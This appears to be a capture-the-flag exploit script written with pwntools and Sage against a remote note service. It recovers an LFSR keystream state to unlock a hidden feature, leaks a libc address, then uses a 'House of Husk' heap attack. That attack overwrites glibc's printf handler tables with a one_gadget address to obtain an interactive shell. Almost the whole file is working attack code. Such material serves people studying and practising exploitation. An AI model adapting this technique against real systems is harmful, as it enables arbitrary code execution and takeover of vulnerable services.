from pwn import *
from sage.all import *
context.log_level = "error"

HOST = "fieldnote.challs.etin4040tpyrc.win"
PORT = 1337

ONE_GADGET = 0xEB9AB
STDOUT = 0x21B780
PRINTF_ARGINFO_T = 0x21B8B0
PRINTF_FUNCTION_T = 0x21C9C8

TARGET_LEN = 0x100

R = PolynomialRing(GF(2), "x")
x = R.gen()
FIELD = GF(2**128, modulus=x**128 + x**7 + x**2 + x + 1, names="a")
alpha = FIELD.gen()
FEEDBACK = (1 << 128) | 0x87
LOW_MASK = (1 << 128) - 1

TRIGGER_INDEX = ord("u") - 2

r = remote(HOST, PORT, ssl=True)
r.recvuntil(b"> ")


def step(state):
    state <<= 1
    if state >> 128 & 1:
        state ^= FEEDBACK
    return state & LOW_MASK


def recover_state(bits):
    seq = [GF(2)(b) for b in bits]
    basis = [1]
    for _ in range(127):
        basis.append(step(basis[-1]))
    mat = Matrix(GF(2), len(bits), 128)
    for col, value in enumerate(basis):
        for row in range(len(bits)):
            mat[row, col] = GF(2)(value & 1)
            value = step(value)
    coeffs = mat.solve_right(vector(GF(2), seq))
    state = 0
    for b, keep in zip(basis, coeffs):
        if keep:
            state ^= b
    return state


def seek_exponent(state):
    for _ in range(256):
        state = step(state)
    return int((FIELD.from_integer(TARGET_LEN) / FIELD.from_integer(state)).log(alpha))


def back():
    r.sendline(b"back")
    r.recvuntil(b"> ")


def status():
    r.sendline(b"status")
    res = r.recvn(8)
    r.recvuntil(b"> ")
    return u64(res)


def rotate(exponent):
    r.sendline(b"rotate")
    r.sendlineafter(b"Exponent: ", f"{exponent:x}".encode())
    r.recvuntil(b"> ")


def create(size, data=b"A"):
    r.sendline(b"new")
    r.sendlineafter(b"Size: ", str(size).encode())
    r.sendlineafter(b"Content: ", data)
    out = r.recvuntil(b"> ")
    s_idx = out.index(b"Note ") + 5
    e_idx = out.index(b" created")
    return int(out[s_idx:e_idx])


def edit(idx, off, value):
    r.sendline(b"edit")
    r.sendlineafter(b"Note ID: ", str(idx).encode())
    r.sendlineafter(b"Offset: ", str(off).encode())
    r.sendlineafter(b"Value: ", str(value).encode())
    return r.recvuntil(b"> ")


def archive(idx):
    r.sendline(b"archive")
    r.sendlineafter(b"Note ID: ", str(idx).encode())
    r.recvuntil(b"> ")


def maintenance():
    r.sendline(b"maint")
    r.recvuntil(b"> ")


def audit():
    r.sendline(b"audit")
    out = r.recvuntil(b"> ")
    hex_chars = set(b"0123456789abcdefABCDEF")
    for i in range(len(out) - 7):
        chunk = out[i:i+8]
        if all(b in hex_chars for b in chunk):
            return int(chunk, 16)
    return 0


def unlock_journal():
    maintenance()
    words = [audit() for _ in range(8)]
    bits = [(word >> i) & 1 for word in words for i in range(31, -1, -1)]
    print(f"{len(bits)} keystream bits")
    state = recover_state(bits)
    print(f"S0 = 0x{state:032x}")
    exponent = seek_exponent(state)
    print(f"exponent = 0x{exponent:x}")
    rotate(exponent)
    back()
    r.sendline(b"sync")
    out = r.recvuntil(b"> ")
    for line in out.split(b"\n"):
        if line.startswith(b"len="):
            length = int(line[4:])

def leak_libc():
    maintenance()
    value = status()
    back()
    libc = value - STDOUT
    print(f"libc = 0x{libc:x}")
    return libc


def house_of_husk(libc):
    p1 = create(0x428)
    g1 = create(0x18)
    p2 = create(0x418)
    create(0x18)
    p3 = create(0x488)
    create(0x18)
    p4 = create(0x478)
    create(0x18)
    print(f"p1={p1} p2={p2} p3={p3} p4={p4} trigger={g1}")
    archive(p1)
    create(0x438)
    archive(p2)
    edit(p1, 0x18, libc + PRINTF_ARGINFO_T - 0x20)
    create(0x438)
    archive(p3)
    create(0x498)
    edit(p4, TRIGGER_INDEX * 8, libc + ONE_GADGET)
    archive(p4)
    edit(p3, 0x18, libc + PRINTF_FUNCTION_T - 0x20)
    create(0x498)
    r.sendline(b"print")
    r.sendlineafter(b"Note ID: ", str(g1).encode())
    r.interactive()


def main():
    unlock_journal()
    libc = leak_libc()
    house_of_husk(libc)

main()
